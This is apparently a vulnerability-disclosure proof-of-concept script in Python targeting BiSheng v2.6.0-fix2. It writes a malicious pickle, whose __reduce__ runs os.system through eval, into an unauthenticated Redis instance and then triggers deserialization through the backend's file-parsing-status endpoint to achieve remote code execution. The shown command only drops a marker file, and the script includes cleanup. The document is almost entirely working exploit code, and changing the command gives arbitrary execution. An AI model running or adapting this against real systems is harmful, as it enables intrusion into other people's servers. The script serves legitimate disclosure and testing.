#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 unauthenticated Redis and pickle deserialization lead to backend RCE (CWE-502, CVSS 8.8)
# Dynamically verified 2026-11-19 against BiSheng v2.6.0-fix2.

import hashlib
import json
import os
import pickle
import secrets
import sys
import urllib.error
import urllib.request

import redis

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
REDIS_HOST = os.environ.get("REDIS_HOST", "127.0.0.1")
REDIS_PORT = int(os.environ.get("REDIS_PORT", "6379"))
REDIS_DB = int(os.environ.get("REDIS_DB", "1"))
COOKIE = os.environ.get("BISHENG_COOKIE", "")

if not COOKIE:
    sys.exit("Set BISHENG_COOKIE to a valid access_token_cookie value.")

tag = secrets.token_hex(4)
marker_text = "BISHENG_POC_" + tag
marker_path = "/tmp/bisheng_poc_" + tag + ".txt"
key = "linsight_file:poc_" + tag
ctl_key = "linsight_file:ctl_" + tag

class _Payload:
    def __reduce__(self):
        command = "echo %s > %s" % (marker_text, marker_path)
        return (eval, ("__import__('os').system(%r)" % command,))

payload = pickle.dumps(_Payload())
print("[*] pickle size:", len(payload), "sha256:", hashlib.sha256(payload).hexdigest())

r = redis.Redis(host=REDIS_HOST, port=REDIS_PORT, db=REDIS_DB,
                socket_connect_timeout=5, socket_timeout=10)
print("[*] PING:", r.ping())
print("[*] requirepass:", repr(r.config_get("requirepass").get("requirepass", "")))
print("[*] protected-mode:", r.config_get("protected-mode").get("protected-mode"))

def post(file_id):
    body = json.dumps({"file_ids": [file_id]}).encode()
    req = urllib.request.Request(BASE + "/api/v1/linsight/workbench/file-parsing-status",
                                 data=body, method="POST")
    req.add_header("Content-Type", "application/json")
    req.add_header("Cookie", "access_token_cookie=" + COOKIE)
    try:
        with urllib.request.urlopen(req, timeout=30) as response:
            return response.status, response.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")

try:
    # Negative control: a non-pickle value must fail inside pickle.loads.
    r.set(ctl_key, b"NOT_A_PICKLE", ex=300)
    print("[*] negative control:", post("ctl_" + tag)[1])

    # Exploit: the crafted pickle is deserialized in the backend process.
    r.set(key, payload, ex=300)
    print("[*] wrote", key)
    status, body = post("poc_" + tag)
    print("[*] HTTP", status)
    print(body)

    print("[*] Verify the marker inside the backend container:")
    print("    docker exec <backend-container> cat " + marker_path)
finally:
    r.delete(key, ctl_key)

print("[*] Cleanup:")
print("    docker exec <backend-container> rm -f " + marker_path)
